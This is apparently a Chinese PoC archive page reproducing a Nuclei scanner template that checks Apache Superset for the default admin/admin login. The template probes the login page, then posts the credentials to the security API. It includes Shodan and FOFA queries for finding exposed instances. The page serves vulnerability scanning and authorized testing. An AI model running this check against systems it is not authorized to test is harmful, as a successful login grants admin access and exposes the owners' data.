---
title: 'superset-default-login: Apache Superset - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Superset
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/superset-default-login.yaml
biupoc_url: https://poc.biu.life/ti/UdRLkVP7gU5V_VvemSo4_rb1QwTYVTwyvblnJrh9Y9jXUpRdkSyLX_FZGKYLZTWsrcMQn7YKRkHGOBzXDwagyXLBSoE
references:
- https://stackoverflow.com/questions/55961428/default-login-for-docker-image-of-superset
- https://github.com/apache/superset/issues/7336
- https://prosperasoft.com/blog/data-insights/apache-superset/default-login-superset-docker/
- https://superset.apache.org/user-docs/quickstart/
- https://github.com/apache/superset/issues/24827
- https://superset.apache.org/admin-docs/configuration/configuring-superset/
- https://vsociety.medium.com/cve-2023-27524-authentication-bypass-in-apache-superset-13071ef6a31a
- https://github.com/apache/superset/issues/10149
- https://pentest-tools.com/vulnerabilities-exploits/apache-superset-default-login_29134
- https://s4e.io/tools/apache-superset-default-login-scanner
---

# superset-default-login: Apache Superset - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UdRLkVP7gU5V_VvemSo4_rb1QwTYVTwyvblnJrh9Y9jXUpRdkSyLX_FZGKYLZTWsrcMQn7YKRkHGOBzXDwagyXLBSoE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Superset
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Apache Superset instance discovered using weak default credentials, allows the attacker to gain admin privilege.

## PoC

```yaml
id: superset-default-login

info:
  name: Apache Superset - Default Login
  author: theamanrawat
  severity: high
  description: |
    Apache Superset instance discovered using weak default credentials, allows the attacker to gain admin privilege.
  reference:
    - https://superset.apache.org/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
  metadata:
    verified: true
    max-request: 2
    vendor: apache
    product: superset
    shodan-query:
      - http.title:"Superset"
      - product:"Apache Superset"
    fofa-query:
      - app="Apache-Superset" || title="Superset"
  tags: default-login,apache,superset,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - '{{BaseURL}}/login/'

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains_any(body, "alt=\"Superset\"", "<title>Superset</title>", "SUPERSET", "superset")'
        condition: and
        internal: true


  - raw:
      - |
        POST /api/v1/security/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}","provider":"db","refresh":true}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "access_toke", "refresh_token")'
        condition: and
# digest: 4a0a0047304502205956ca43fb9a729b1db5e6ff70709e37f5e5dfd61132be75700e0998df088f99022100e303e69a985afdbaab56183235817896dcf9640398942860b08225758842417c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_superset-default-login-apache-superset-default-login.yaml`](../../pocs/2026/2026_superset-default-login-apache-superset-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/superset-default-login.yaml
- https://stackoverflow.com/questions/55961428/default-login-for-docker-image-of-superset
- https://github.com/apache/superset/issues/7336
- https://prosperasoft.com/blog/data-insights/apache-superset/default-login-superset-docker/
- https://superset.apache.org/user-docs/quickstart/
- https://github.com/apache/superset/issues/24827
- https://superset.apache.org/admin-docs/configuration/configuring-superset/
- https://vsociety.medium.com/cve-2023-27524-authentication-bypass-in-apache-superset-13071ef6a31a
- https://github.com/apache/superset/issues/10149
- https://pentest-tools.com/vulnerabilities-exploits/apache-superset-default-login_29134
- https://s4e.io/tools/apache-superset-default-login-scanner
